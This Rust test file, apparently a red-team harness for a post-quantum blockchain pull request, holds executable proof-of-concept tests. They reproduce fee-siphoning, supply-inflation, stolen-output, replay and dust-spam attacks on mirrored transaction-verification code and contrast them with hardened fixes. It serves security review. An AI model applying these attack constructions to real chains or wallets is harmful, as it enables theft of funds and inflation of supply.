//! Tier T4 executable red-team harness for RFC-003 PR #48 (`408b54e7`).
//!
//! Modules:
//! - `sha256`, `fips205`, `pr48_templates`: verbatim mirrors of PR #48's
//!   `crates/slh-dsa-fips205` at commit `408b54e742eea9bbd26e78e4c4f5bb14e919cf00`.
//! - `hardened`: reference fixes closing all six reproduced breaks.

pub mod fips205;
pub mod hardened;
pub mod pr48_templates;
pub mod sha256;

#[cfg(test)]
mod tests {
    use core_types::emission::block_subsidy;

    use crate::fips205::{slh_sign, slh_verify, PublicKey, SecretKey};
    use crate::hardened::{
        chain_bound_context, hash_all_input_amounts, hash_all_input_templates, sighash_v2,
        slh_sign_checked, validate_template_hardened, verify_coinbase_transaction,
        verify_input_spend_hardened, verify_regular_transaction, HardenedError, TX_VERSION_V1,
    };
    use crate::pr48_templates::{
        pubkey_hash, sighash_v1, verify_input_spend, verify_transaction, InputWitness,
        MultisigSignerWitness, OutPoint, SpendTemplate, SpentUtxo, TemplateError, TxCore,
        TxInputCore, TxOutput, TxWitness, BRANCH_HTLC_HASHLOCK, BRANCH_HTLC_TIMEOUT_MULTISIG,
        BRANCH_P2PQH, BRANCH_P2PQH_CLTV, L1_SLH_DSA_CONTEXT, MAX_SUPPLY_ATOMS,
    };
    use crate::sha256::sha256;

    // Official NIST ACVP SLH-DSA-keyGen-FIPS205 tcId=1, 2, 3 secret keys (64 bytes each).
    const ACVP_SK1_HEX: &str = "1010A04FBDBBE331EF54E52B4E58BCB00A7334AC5998AF386CD155D989D6246C50DB57E8F03F02B7C670E4611F07C8CF3C91E93CD3E8586312337465D64B2056";
    const ACVP_SK2_HEX: &str = "B7B737F12B3126A62C1AB73D2CA01ADEC2167A2459932E6FF8F10367F8467F469F564C6AB55A5F663F8BC049666EFC896B21ACB2ABF1D74E993FC76E06DB1962";
    const ACVP_SK3_HEX: &str = "B5115CE989668E700771AB7FE5B8F3E1AC448A60890EBB7A2335FB38DB696E178096548A91C3A0F686BA9ACFBC0D06A81F878F269B0687BE4FA53264A8556C85";

    const MAINNET_CHAIN_ID: [u8; 32] = [0xA1; 32];
    const TESTNET_CHAIN_ID: [u8; 32] = [0xB2; 32];

    fn decode_hex(hex: &str) -> Vec<u8> {
        (0..hex.len())
            .step_by(2)
            .map(|i| u8::from_str_radix(&hex[i..i + 2], 16).expect("valid hex"))
            .collect()
    }

    fn keypair(hex: &str) -> (SecretKey, PublicKey) {
        let sk = SecretKey::from_bytes(&decode_hex(hex)).expect("valid ACVP sk");
        let pk = sk.public_key();
        (sk, pk)
    }

    fn outpoint(tag: u8, vout: u32) -> OutPoint {
        OutPoint {
            txid: [tag; 32],
            vout,
        }
    }

    /// Break 1a (CRITICAL): Classic BIP-143 multi-input fee-siphoning attack on PR #48's
    /// `sighash_v1` (`templates.rs:376-399`), directly falsifying RFC-003 Section 3.2 line 109
    /// ("protects offline signers from fee siphoning") and Section 4.2 CoinJoin/PayJoin safety.
    ///
    /// Two parties (or one hardware wallet across two signing requests) each check conservation
    /// using the host's false claim for the peer input (10,000 atoms) and approve a 10,000-atom
    /// fee (0.0001 coin). Because `sighash_v1` omits other inputs' amounts, both real FIPS 205
    /// signatures combine into a valid transaction that siphons 100,000,000 atoms (1.00 coin,
    /// 10,000x the approved fee, 50.00% of total funds) to the miner.
    #[test]
    fn break_1a_pr48_bip143_2input_coinjoin_fee_siphoning_10000x() {
        let (sk1, pk1) = keypair(ACVP_SK1_HEX);
        let (sk2, pk2) = keypair(ACVP_SK2_HEX);

        let op0 = outpoint(0x11, 0);
        let op1 = outpoint(0x22, 0);

        let utxo0 = SpentUtxo::new(
            op0,
            100_000_000,
            10,
            SpendTemplate::P2Pqh {
                pubkey_hash: pubkey_hash(&pk1),
            },
        )
        .expect("utxo0");
        let utxo1 = SpentUtxo::new(
            op1,
            100_000_000,
            10,
            SpendTemplate::P2Pqh {
                pubkey_hash: pubkey_hash(&pk2),
            },
        )
        .expect("utxo1");

        let tx_core = TxCore {
            version: TX_VERSION_V1,
            lock_time: 20,
            inputs: vec![
                TxInputCore {
                    prevout: op0,
                    sequence: 0,
                },
                TxInputCore {
                    prevout: op1,
                    sequence: 0,
                },
            ],
            outputs: vec![TxOutput {
                amount_atoms: 100_000_000,
                template_hash: utxo0.template_hash,
            }],
        };
        let txid = tx_core.txid();

        // Signer 0 sees host's claim: input 0 = 100,000,000, input 1 = 10,000 -> fee = 10,000.
        let signer0_approved_fee = (utxo0.amount_atoms + 10_000) - tx_core.outputs[0].amount_atoms;
        assert_eq!(signer0_approved_fee, 10_000);
        let d0 = sighash_v1(
            &txid,
            0,
            &op0,
            utxo0.amount_atoms,
            &utxo0.template_hash,
            BRANCH_P2PQH,
            None,
        );
        let sig0 = slh_sign(&d0, L1_SLH_DSA_CONTEXT, &sk1)
            .expect("sig0")
            .to_vec();

        // Signer 1 sees host's claim: input 0 = 10,000, input 1 = 100,000,000 -> fee = 10,000.
        let signer1_approved_fee = (10_000 + utxo1.amount_atoms) - tx_core.outputs[0].amount_atoms;
        assert_eq!(signer1_approved_fee, 10_000);
        let d1 = sighash_v1(
            &txid,
            1,
            &op1,
            utxo1.amount_atoms,
            &utxo1.template_hash,
            BRANCH_P2PQH,
            None,
        );
        let sig1 = slh_sign(&d1, L1_SLH_DSA_CONTEXT, &sk2)
            .expect("sig1")
            .to_vec();

        let witness = TxWitness {
            input_witnesses: vec![
                InputWitness::P2Pqh {
                    pubkey: pk1,
                    signature: sig0,
                },
                InputWitness::P2Pqh {
                    pubkey: pk2,
                    signature: sig1,
                },
            ],
        };

        // PR #48 accepts the combined transaction and siphons 100,000,000 atoms (10,000x fee).
        let summary =
            verify_transaction(&tx_core, &witness, &[utxo0.clone(), utxo1.clone()], 25, 0)
                .expect("PR #48 accepts fee-siphoning transaction");
        assert_eq!(summary.total_inputs, 200_000_000);
        assert_eq!(summary.total_outputs, 100_000_000);
        assert_eq!(summary.fee_atoms, 100_000_000);
        assert_eq!(summary.fee_atoms / signer0_approved_fee, 10_000);

        // Hardened `sighash_v2` commits to `sha_amounts` across all inputs: a signature created
        // under the lied peer amount (10,000) fails against the real UTXO set (100,000,000).
        let mut lied_utxo1 = utxo1.clone();
        lied_utxo1.amount_atoms = 10_000;
        let lied_sha_amounts = hash_all_input_amounts(&[utxo0.clone(), lied_utxo1]);
        let real_sha_amounts = hash_all_input_amounts(&[utxo0.clone(), utxo1.clone()]);
        assert_ne!(lied_sha_amounts, real_sha_amounts);

        let sha_templates = hash_all_input_templates(&[utxo0.clone(), utxo1.clone()]);
        let ctx_v2 = chain_bound_context(&MAINNET_CHAIN_ID);

        let lied_d0 = sighash_v2(
            &MAINNET_CHAIN_ID,
            &txid,
            &lied_sha_amounts,
            &sha_templates,
            0,
            &op0,
            utxo0.amount_atoms,
            &utxo0.template_hash,
            BRANCH_P2PQH,
            None,
        );
        let lied_sig0 = slh_sign_checked(&lied_d0, &ctx_v2, &sk1, None)
            .expect("sign lied")
            .to_vec();

        let mut lied_utxo0 = utxo0.clone();
        lied_utxo0.amount_atoms = 10_000;
        let lied_sha_amounts_1 = hash_all_input_amounts(&[lied_utxo0, utxo1.clone()]);
        let lied_d1 = sighash_v2(
            &MAINNET_CHAIN_ID,
            &txid,
            &lied_sha_amounts_1,
            &sha_templates,
            1,
            &op1,
            utxo1.amount_atoms,
            &utxo1.template_hash,
            BRANCH_P2PQH,
            None,
        );
        let lied_sig1 = slh_sign_checked(&lied_d1, &ctx_v2, &sk2, None)
            .expect("sign lied 1")
            .to_vec();

        let lied_wit_v2 = TxWitness {
            input_witnesses: vec![
                InputWitness::P2Pqh {
                    pubkey: pk1,
                    signature: lied_sig0,
                },
                InputWitness::P2Pqh {
                    pubkey: pk2,
                    signature: lied_sig1,
                },
            ],
        };
        assert_eq!(
            verify_regular_transaction(
                &MAINNET_CHAIN_ID,
                &tx_core,
                &lied_wit_v2,
                &[utxo0, utxo1],
                25,
            ),
            Err(HardenedError::InvalidSignature)
        );
    }

    /// Break 1b (CRITICAL): Scaling the fee-siphoning attack to N = 5 inputs owned by a single
    /// offline hardware wallet (`1.00` coin each = `5.00` coins total, `1.00` coin output).
    /// Each signing request claims the other 4 inputs hold 2,500 atoms each (approved fee
    /// 10,000 atoms), yet PR #48 accepts the combined witness and siphons 400,000,000 atoms
    /// (`4.00` coins = 80.00% of spent funds, 40,000x the approved fee).
    #[test]
    fn break_1b_pr48_bip143_5input_hardware_wallet_fee_siphoning_40000x() {
        let (sk1, pk1) = keypair(ACVP_SK1_HEX);
        let tpl = SpendTemplate::P2Pqh {
            pubkey_hash: pubkey_hash(&pk1),
        };
        let n_inputs = 5u32;

        let mut utxos = Vec::new();
        let mut inputs = Vec::new();
        for i in 0..n_inputs {
            let op = outpoint(0x30 + i as u8, i);
            utxos.push(SpentUtxo::new(op, 100_000_000, 10, tpl.clone()).expect("utxo"));
            inputs.push(TxInputCore {
                prevout: op,
                sequence: 0,
            });
        }

        let tx_core = TxCore {
            version: TX_VERSION_V1,
            lock_time: 20,
            inputs,
            outputs: vec![TxOutput {
                amount_atoms: 100_000_000,
                template_hash: utxos[0].template_hash,
            }],
        };
        let txid = tx_core.txid();

        let mut input_witnesses = Vec::new();
        for (i, u) in utxos.iter().enumerate() {
            // Host claims the 4 peer inputs are 2,500 atoms each -> 10,000-atom fee approved.
            let claimed_fee = (u.amount_atoms + 4 * 2_500) - tx_core.outputs[0].amount_atoms;
            assert_eq!(claimed_fee, 10_000);
            let digest = sighash_v1(
                &txid,
                i as u32,
                &u.outpoint,
                u.amount_atoms,
                &u.template_hash,
                BRANCH_P2PQH,
                None,
            );
            let sig = slh_sign(&digest, L1_SLH_DSA_CONTEXT, &sk1)
                .expect("sign")
                .to_vec();
            input_witnesses.push(InputWitness::P2Pqh {
                pubkey: pk1,
                signature: sig,
            });
        }

        let summary = verify_transaction(
            &tx_core,
            &TxWitness { input_witnesses },
            &utxos,
            25,
            0,
        )
        .expect("PR #48 accepts 5-input fee siphon");
        assert_eq!(summary.total_inputs, 500_000_000);
        assert_eq!(summary.total_outputs, 100_000_000);
        assert_eq!(summary.fee_atoms, 400_000_000); // 80% stolen, 40,000x approved fee
    }

    /// Break 2a (CRITICAL): Unbounded per-transaction supply inflation in PR #48's
    /// `verify_transaction` (`templates.rs:411-451`, `647-692`). At post-terminal-halving
    /// height `6,930,000` where `core_types::emission::block_subsidy(6_930_000) == 0`, a
    /// regular signed 1-input spend of 100 atoms mints `2,099,999,999,999,900` atoms
    /// (`20,999,999.999999` coins, reaching 100% of `MAX_SUPPLY_ATOMS` in one tx).
    #[test]
    fn break_2a_pr48_post_halving_single_tx_mints_full_21m_supply_cap() {
        let (sk1, pk1) = keypair(ACVP_SK1_HEX);
        let op = outpoint(0x41, 0);
        let utxo = SpentUtxo::new(
            op,
            100,
            10,
            SpendTemplate::P2Pqh {
                pubkey_hash: pubkey_hash(&pk1),
            },
        )
        .expect("utxo");

        let post_halving_height = 6_930_000u64;
        assert_eq!(block_subsidy(post_halving_height), 0);

        let tx_core = TxCore {
            version: TX_VERSION_V1,
            lock_time: post_halving_height,
            inputs: vec![TxInputCore {
                prevout: op,
                sequence: 0,
            }],
            outputs: vec![TxOutput {
                amount_atoms: MAX_SUPPLY_ATOMS,
                template_hash: utxo.template_hash,
            }],
        };
        let digest = sighash_v1(
            &tx_core.txid(),
            0,
            &op,
            utxo.amount_atoms,
            &utxo.template_hash,
            BRANCH_P2PQH,
            None,
        );
        let sig = slh_sign(&digest, L1_SLH_DSA_CONTEXT, &sk1)
            .expect("sign")
            .to_vec();
        let witness = TxWitness {
            input_witnesses: vec![InputWitness::P2Pqh {
                pubkey: pk1,
                signature: sig,
            }],
        };

        let summary = verify_transaction(
            &tx_core,
            &witness,
            &[utxo.clone()],
            post_halving_height,
            MAX_SUPPLY_ATOMS - 100,
        )
        .expect("PR #48 mints full 21M supply cap at post-halving height");
        assert_eq!(summary.total_inputs, 100);
        assert_eq!(summary.subsidy, MAX_SUPPLY_ATOMS - 100);
        assert_eq!(summary.total_outputs, MAX_SUPPLY_ATOMS);

        // Hardened verifier rejects any non-coinbase output exceeding spent inputs.
        assert_eq!(
            verify_regular_transaction(
                &MAINNET_CHAIN_ID,
                &tx_core,
                &witness,
                &[utxo],
                post_halving_height,
            ),
            Err(HardenedError::InflationDetected)
        );
    }

    /// Break 2b (CRITICAL): PR #48's `verify_transaction` rejects genuine 0-input coinbase
    /// transactions (`EmptyTransaction`, `templates.rs:654`), while permitting N regular
    /// signed transactions in the same block to each claim `block_subsidy(height)` (5x
    /// emission multiplication here).
    #[test]
    fn break_2b_pr48_multi_tx_subsidy_multiplication_and_coinbase_deadlock() {
        let (sk1, pk1) = keypair(ACVP_SK1_HEX);
        let height = 100u64;
        let sub = block_subsidy(height);
        assert_eq!(sub, 5_000_000_000);

        let pkh = pubkey_hash(&pk1);
        let tpl = SpendTemplate::P2Pqh { pubkey_hash: pkh };

        // 1. Genuine 0-input coinbase transaction is rejected by PR #48!
        let coinbase_tx = TxCore {
            version: TX_VERSION_V1,
            lock_time: height,
            inputs: vec![],
            outputs: vec![TxOutput {
                amount_atoms: sub,
                template_hash: tpl.template_hash(),
            }],
        };
        assert_eq!(
            verify_transaction(
                &coinbase_tx,
                &TxWitness {
                    input_witnesses: vec![],
                },
                &[],
                height,
                sub,
            ),
            Err(TemplateError::EmptyTransaction)
        );

        // Hardened coinbase verifier accepts legitimate coinbase and rejects post-halving subsidy.
        let cb_ok = verify_coinbase_transaction(&coinbase_tx, height, sub, 0)
            .expect("hardened coinbase accepts valid subsidy");
        assert_eq!(cb_ok.subsidy, 5_000_000_000);
        assert_eq!(
            verify_coinbase_transaction(&coinbase_tx, 6_930_000, sub, 0),
            Err(HardenedError::SubsidyExceedsSchedule)
        );

        // 2. Five regular transactions in block 100 each mint `block_subsidy(100)` = 250 coins total.
        let mut total_minted_in_block = 0u64;
        for i in 0u8..5 {
            let op = outpoint(0x50 + i, 0);
            let utxo = SpentUtxo::new(op, 1_000, 10, tpl.clone()).expect("utxo");
            let tx = TxCore {
                version: TX_VERSION_V1,
                lock_time: height,
                inputs: vec![TxInputCore {
                    prevout: op,
                    sequence: 0,
                }],
                outputs: vec![TxOutput {
                    amount_atoms: 1_000 + sub,
                    template_hash: utxo.template_hash,
                }],
            };
            let digest = sighash_v1(
                &tx.txid(),
                0,
                &op,
                utxo.amount_atoms,
                &utxo.template_hash,
                BRANCH_P2PQH,
                None,
            );
            let sig = slh_sign(&digest, L1_SLH_DSA_CONTEXT, &sk1)
                .expect("sign")
                .to_vec();
            let wit = TxWitness {
                input_witnesses: vec![InputWitness::P2Pqh {
                    pubkey: pk1,
                    signature: sig,
                }],
            };
            let summary =
                verify_transaction(&tx, &wit, &[utxo], height, sub).expect("PR #48 mints subsidy");
            total_minted_in_block += summary.subsidy;
        }
        assert_eq!(total_minted_in_block, 5 * sub);
    }

    /// Break 3 (CRITICAL): `pub fn verify_input_spend` (`templates.rs:472-512`) defensively
    /// recomputes `utxo.template.template_hash()` yet trusts caller-supplied `tx_core_hash`
    /// without checking `ct_eq(tx_core_hash, &tx_core.txid())`. Alice's real signature for
    /// `tx_honest` (paying Bob) authenticates `tx_stolen` (redirecting 100% of value to an
    /// attacker and mutating `version`).
    #[test]
    fn break_3_pr48_verify_input_spend_unverified_tx_core_hash_output_theft() {
        let (sk_alice, pk_alice) = keypair(ACVP_SK1_HEX);
        let (_, pk_bob) = keypair(ACVP_SK2_HEX);
        let (_, pk_attacker) = keypair(ACVP_SK3_HEX);

        let op = outpoint(0x61, 0);
        let utxo = SpentUtxo::new(
            op,
            100_000_000,
            10,
            SpendTemplate::P2Pqh {
                pubkey_hash: pubkey_hash(&pk_alice),
            },
        )
        .expect("utxo");

        let tx_honest = TxCore {
            version: TX_VERSION_V1,
            lock_time: 15,
            inputs: vec![TxInputCore {
                prevout: op,
                sequence: 0,
            }],
            outputs: vec![TxOutput {
                amount_atoms: 99_990_000,
                template_hash: SpendTemplate::P2Pqh {
                    pubkey_hash: pubkey_hash(&pk_bob),
                }
                .template_hash(),
            }],
        };
        let honest_txid = tx_honest.txid();
        let digest = sighash_v1(
            &honest_txid,
            0,
            &op,
            utxo.amount_atoms,
            &utxo.template_hash,
            BRANCH_P2PQH,
            None,
        );
        let sig = slh_sign(&digest, L1_SLH_DSA_CONTEXT, &sk_alice)
            .expect("alice signs honest tx")
            .to_vec();
        let witness = InputWitness::P2Pqh {
            pubkey: pk_alice,
            signature: sig,
        };

        let tx_stolen = TxCore {
            version: TX_VERSION_V1,
            lock_time: 15,
            inputs: tx_honest.inputs.clone(),
            outputs: vec![TxOutput {
                amount_atoms: 99_990_000,
                template_hash: SpendTemplate::P2Pqh {
                    pubkey_hash: pubkey_hash(&pk_attacker),
                }
                .template_hash(),
            }],
        };
        assert_ne!(tx_stolen.txid(), honest_txid);

        // PR #48 returns Ok(()) for tx_stolen using Alice's witness for tx_honest!
        assert_eq!(
            verify_input_spend(&tx_stolen, &honest_txid, 0, &utxo, &witness, 20),
            Ok(())
        );

        // Hardened `verify_input_spend_hardened` rejects mismatched tx_core_hash immediately.
        let sha_amounts = hash_all_input_amounts(std::slice::from_ref(&utxo));
        let sha_templates = hash_all_input_templates(std::slice::from_ref(&utxo));
        assert_eq!(
            verify_input_spend_hardened(
                &MAINNET_CHAIN_ID,
                &tx_stolen,
                &honest_txid,
                &sha_amounts,
                &sha_templates,
                0,
                &utxo,
                &witness,
                20,
            ),
            Err(HardenedError::TxCoreHashMismatch)
        );
    }

    /// Break 4a (HIGH): Pre-confirmation ("time-travel") UTXO spends (`templates.rs:472-643`).
    /// `verify_input_spend` ignores `utxo.confirm_height` for `P2Pqh`, `P2PqhCltv`,
    /// `HtlcHashlock`, and `HtlcTimeoutMultisig`, accepting spends at `spend_height = 0` of
    /// UTXOs that will not be confirmed until block `10,000`.
    #[test]
    fn break_4a_pr48_pre_confirmation_time_travel_spend_across_four_branches() {
        let (sk1, pk1) = keypair(ACVP_SK1_HEX);
        let op = outpoint(0x71, 0);
        let future_confirm = 10_000u64;
        let spend_height = 0u64;

        let p2pqh_utxo = SpentUtxo::new(
            op,
            50_000,
            future_confirm,
            SpendTemplate::P2Pqh {
                pubkey_hash: pubkey_hash(&pk1),
            },
        )
        .expect("p2pqh utxo");
        let tx_core = TxCore {
            version: TX_VERSION_V1,
            lock_time: 0,
            inputs: vec![TxInputCore {
                prevout: op,
                sequence: 0,
            }],
            outputs: vec![TxOutput {
                amount_atoms: 49_000,
                template_hash: p2pqh_utxo.template_hash,
            }],
        };
        let txid = tx_core.txid();

        // 1. P2PQH time-travel spend (confirm_height=10,000, spend_height=0).
        let d_p2pqh = sighash_v1(
            &txid,
            0,
            &op,
            p2pqh_utxo.amount_atoms,
            &p2pqh_utxo.template_hash,
            BRANCH_P2PQH,
            None,
        );
        let w_p2pqh = TxWitness {
            input_witnesses: vec![InputWitness::P2Pqh {
                pubkey: pk1,
                signature: slh_sign(&d_p2pqh, L1_SLH_DSA_CONTEXT, &sk1)
                    .expect("sign")
                    .to_vec(),
            }],
        };
        assert!(verify_transaction(&tx_core, &w_p2pqh, &[p2pqh_utxo.clone()], spend_height, 0).is_ok());

        // 2. P2PQH_CLTV time-travel spend (unlock_height=0, confirm_height=10,000, spend_height=0).
        let cltv_utxo = SpentUtxo::new(
            op,
            50_000,
            future_confirm,
            SpendTemplate::P2PqhCltv {
                pubkey_hash: pubkey_hash(&pk1),
                unlock_height: 0,
            },
        )
        .expect("cltv utxo");
        let d_cltv = sighash_v1(
            &txid,
            0,
            &op,
            cltv_utxo.amount_atoms,
            &cltv_utxo.template_hash,
            BRANCH_P2PQH_CLTV,
            None,
        );
        let w_cltv = TxWitness {
            input_witnesses: vec![InputWitness::P2PqhCltv {
                pubkey: pk1,
                signature: slh_sign(&d_cltv, L1_SLH_DSA_CONTEXT, &sk1)
                    .expect("sign")
                    .to_vec(),
            }],
        };
        assert!(verify_transaction(&tx_core, &w_cltv, &[cltv_utxo], spend_height, 0).is_ok());

        // 3 & 4. HTLC Hashlock and Timeout Multisig time-travel spends at spend_height=0.
        let preimage = [0x42u8; 32];
        let htlc_utxo = SpentUtxo::new(
            op,
            50_000,
            future_confirm,
            SpendTemplate::HtlcOrMultisig {
                hash_lock: sha256(&preimage),
                receiver_pubkey_hash: pubkey_hash(&pk1),
                timeout_height: 0,
                threshold_k: 1,
                fallback_pubkey_hashes: vec![pubkey_hash(&pk1)],
            },
        )
        .expect("htlc utxo");

        let d_hl = sighash_v1(
            &txid,
            0,
            &op,
            htlc_utxo.amount_atoms,
            &htlc_utxo.template_hash,
            BRANCH_HTLC_HASHLOCK,
            None,
        );
        let w_hl = TxWitness {
            input_witnesses: vec![InputWitness::HtlcHashlock {
                preimage: preimage.to_vec(),
                receiver_pubkey: pk1,
                signature: slh_sign(&d_hl, L1_SLH_DSA_CONTEXT, &sk1)
                    .expect("sign")
                    .to_vec(),
            }],
        };
        assert!(verify_transaction(&tx_core, &w_hl, &[htlc_utxo.clone()], spend_height, 0).is_ok());

        let d_to = sighash_v1(
            &txid,
            0,
            &op,
            htlc_utxo.amount_atoms,
            &htlc_utxo.template_hash,
            BRANCH_HTLC_TIMEOUT_MULTISIG,
            Some(0),
        );
        let w_to = TxWitness {
            input_witnesses: vec![InputWitness::HtlcTimeoutMultisig {
                signers: vec![MultisigSignerWitness {
                    signer_index: 0,
                    pubkey: pk1,
                    signature: slh_sign(&d_to, L1_SLH_DSA_CONTEXT, &sk1)
                        .expect("sign")
                        .to_vec(),
                }],
            }],
        };
        assert!(verify_transaction(&tx_core, &w_to, &[htlc_utxo], spend_height, 0).is_ok());

        // Hardened verifier rejects spending before confirmation unconditionally.
        assert_eq!(
            verify_regular_transaction(
                &MAINNET_CHAIN_ID,
                &tx_core,
                &w_p2pqh,
                &[p2pqh_utxo],
                spend_height,
            ),
            Err(HardenedError::SpendBeforeConfirmation)
        );
    }

    /// Break 4b (HIGH): Degenerate zero-timelock `P2PqhCltv` (`unlock_height = 0`) and
    /// `HtlcOrMultisig` (`timeout_height = 0` or `timeout_height <= confirm_height`) pass
    /// PR #48's `SpendTemplate::validate()` (`templates.rs:162-196`), even though PR #48
    /// explicitly rejects `relative_blocks = 0` for `P2PqhCsv`.
    #[test]
    fn break_4b_pr48_zero_timelock_cltv_and_htlc_degenerate_acceptance() {
        let (_, pk1) = keypair(ACVP_SK1_HEX);
        let pkh = pubkey_hash(&pk1);

        let zero_cltv = SpendTemplate::P2PqhCltv {
            pubkey_hash: pkh,
            unlock_height: 0,
        };
        let zero_htlc = SpendTemplate::HtlcOrMultisig {
            hash_lock: [0x11; 32],
            receiver_pubkey_hash: pkh,
            timeout_height: 0,
            threshold_k: 1,
            fallback_pubkey_hashes: vec![pkh],
        };

        // PR #48 accepts both zero-timelock templates.
        assert_eq!(zero_cltv.validate(), Ok(()));
        assert_eq!(zero_htlc.validate(), Ok(()));

        // Hardened validation rejects both.
        assert_eq!(
            validate_template_hardened(&zero_cltv),
            Err(HardenedError::InvalidAbsoluteTimelock)
        );
        assert_eq!(
            validate_template_hardened(&zero_htlc),
            Err(HardenedError::InvalidHtlcTimeout)
        );
    }

    /// Break 5a (HIGH): Cross-chain / fork signature replay (`templates.rs:32-38`, `117-134`,
    /// `376-399`). Neither `txid`, `sighash_v1`, nor `L1_SLH_DSA_CONTEXT` commits to a chain ID
    /// or genesis hash. A signed Testnet or minority-fork spend verifies identically on Mainnet.
    #[test]
    fn break_5a_pr48_cross_chain_fork_signature_replay() {
        let (sk1, pk1) = keypair(ACVP_SK1_HEX);
        let op = outpoint(0x81, 0);
        let utxo = SpentUtxo::new(
            op,
            250_000,
            10,
            SpendTemplate::P2Pqh {
                pubkey_hash: pubkey_hash(&pk1),
            },
        )
        .expect("utxo");
        let tx_core = TxCore {
            version: TX_VERSION_V1,
            lock_time: 15,
            inputs: vec![TxInputCore {
                prevout: op,
                sequence: 0,
            }],
            outputs: vec![TxOutput {
                amount_atoms: 249_000,
                template_hash: utxo.template_hash,
            }],
        };

        // Signed on Testnet under PR #48 (no chain_id parameter exists in sighash_v1 or verify_transaction).
        let digest = sighash_v1(
            &tx_core.txid(),
            0,
            &op,
            utxo.amount_atoms,
            &utxo.template_hash,
            BRANCH_P2PQH,
            None,
        );
        let sig = slh_sign(&digest, L1_SLH_DSA_CONTEXT, &sk1)
            .expect("sign")
            .to_vec();
        let wit = TxWitness {
            input_witnesses: vec![InputWitness::P2Pqh {
                pubkey: pk1,
                signature: sig,
            }],
        };
        assert!(verify_transaction(&tx_core, &wit, &[utxo.clone()], 20, 0).is_ok());

        // Hardened v2 binds `chain_id` into both `sighash_v2` and the FIPS 205 context:
        // a valid Testnet witness fails cleanly on Mainnet.
        let sha_amounts = hash_all_input_amounts(std::slice::from_ref(&utxo));
        let sha_templates = hash_all_input_templates(std::slice::from_ref(&utxo));
        let d_testnet = sighash_v2(
            &TESTNET_CHAIN_ID,
            &tx_core.txid(),
            &sha_amounts,
            &sha_templates,
            0,
            &op,
            utxo.amount_atoms,
            &utxo.template_hash,
            BRANCH_P2PQH,
            None,
        );
        let sig_testnet = slh_sign_checked(
            &d_testnet,
            &chain_bound_context(&TESTNET_CHAIN_ID),
            &sk1,
            None,
        )
        .expect("testnet sign")
        .to_vec();
        let wit_testnet = TxWitness {
            input_witnesses: vec![InputWitness::P2Pqh {
                pubkey: pk1,
                signature: sig_testnet,
            }],
        };
        assert!(verify_regular_transaction(
            &TESTNET_CHAIN_ID,
            &tx_core,
            &wit_testnet,
            std::slice::from_ref(&utxo),
            20,
        )
        .is_ok());
        assert_eq!(
            verify_regular_transaction(
                &MAINNET_CHAIN_ID,
                &tx_core,
                &wit_testnet,
                &[utxo],
                20,
            ),
            Err(HardenedError::InvalidSignature)
        );
    }

    /// Break 5b (HIGH): Unvalidated `tx_core.version` (`0`, `u32::MAX`) and unbounded
    /// zero-value (`amount_atoms == 0`) UTXO output spam in PR #48 (`templates.rs:411-451`,
    /// `647-692`). One 100-atom input creates 1,000 zero-value outputs (40 KB permanent UTXO
    /// state) at 0 fee under `version = u32::MAX`.
    #[test]
    fn break_5b_pr48_unvalidated_tx_version_and_zero_value_dust_utxo_bloat() {
        let (sk1, pk1) = keypair(ACVP_SK1_HEX);
        let op = outpoint(0x82, 0);
        let utxo = SpentUtxo::new(
            op,
            100,
            10,
            SpendTemplate::P2Pqh {
                pubkey_hash: pubkey_hash(&pk1),
            },
        )
        .expect("utxo");

        let mut outputs = vec![TxOutput {
            amount_atoms: 100,
            template_hash: utxo.template_hash,
        }];
        for i in 0u32..1_000 {
            let mut h = [0u8; 32];
            h[..4].copy_from_slice(&i.to_be_bytes());
            outputs.push(TxOutput {
                amount_atoms: 0,
                template_hash: h,
            });
        }

        let tx_core = TxCore {
            version: u32::MAX,
            lock_time: 10,
            inputs: vec![TxInputCore {
                prevout: op,
                sequence: 0,
            }],
            outputs,
        };
        let digest = sighash_v1(
            &tx_core.txid(),
            0,
            &op,
            utxo.amount_atoms,
            &utxo.template_hash,
            BRANCH_P2PQH,
            None,
        );
        let sig = slh_sign(&digest, L1_SLH_DSA_CONTEXT, &sk1)
            .expect("sign")
            .to_vec();
        let wit = TxWitness {
            input_witnesses: vec![InputWitness::P2Pqh {
                pubkey: pk1,
                signature: sig,
            }],
        };

        let summary = verify_transaction(&tx_core, &wit, &[utxo.clone()], 15, 0)
            .expect("PR #48 accepts u32::MAX version and 1,000 zero-atom outputs");
        assert_eq!(summary.fee_atoms, 0);
        assert_eq!(tx_core.outputs.len(), 1_001);

        // Hardened verifier rejects unsupported version and zero-value outputs before crypto.
        assert_eq!(
            verify_regular_transaction(&MAINNET_CHAIN_ID, &tx_core, &wit, &[utxo.clone()], 15),
            Err(HardenedError::UnsupportedVersion)
        );
        let mut v1_dust_tx = tx_core;
        v1_dust_tx.version = TX_VERSION_V1;
        assert_eq!(
            verify_regular_transaction(&MAINNET_CHAIN_ID, &v1_dust_tx, &wit, &[utxo], 15),
            Err(HardenedError::ZeroValueOutput)
        );
    }

    /// Break 6 (MEDIUM): `slh_sign_chunks` (`fips205.rs:665-714`) computes the true top XMSS
    /// root at `layer == D - 1` and discards it without checking `ct_eq(&root, &sk.pk_root)`.
    /// A 1-bit flip in `sk.pk_root` silently produces `Ok(sig)` carrying the exact same `R` as
    /// the genuine signature (since `PRF_msg` omits `PK.root`), yet fails verification under
    /// both the real public key and `corrupted_sk.public_key()`.
    #[test]
    fn break_6_pr48_slh_sign_discards_top_xmss_root_and_emits_unverifiable_sig() {
        let (sk, pk) = keypair(ACVP_SK1_HEX);
        let mut corrupted_sk = sk.clone();
        corrupted_sk.pk_root[0] ^= 0x01;

        let msg = b"PQR-L1-fault-check-payload";
        let honest_sig = slh_sign(msg, L1_SLH_DSA_CONTEXT, &sk).expect("honest sign");
        let corrupted_sig =
            slh_sign(msg, L1_SLH_DSA_CONTEXT, &corrupted_sk).expect("PR #48 silently returns Ok");

        // R = PRF_msg(SK.prf, opt_rand, M') does not depend on PK.root -> identical R!
        assert_eq!(&honest_sig[..16], &corrupted_sig[..16]);
        assert!(slh_verify(msg, &honest_sig, L1_SLH_DSA_CONTEXT, &pk));
        assert!(!slh_verify(msg, &corrupted_sig, L1_SLH_DSA_CONTEXT, &pk));
        assert!(!slh_verify(
            msg,
            &corrupted_sig,
            L1_SLH_DSA_CONTEXT,
            &corrupted_sk.public_key()
        ));

        // Hardened `slh_sign_checked` catches the root mismatch before releasing any bytes.
        assert_eq!(
            slh_sign_checked(msg, L1_SLH_DSA_CONTEXT, &corrupted_sk, None),
            Err(HardenedError::CorruptedSecretKeyRoot)
        );
    }

    /// Verifies that the hardened reference implementation accepts valid multi-input v2 spends
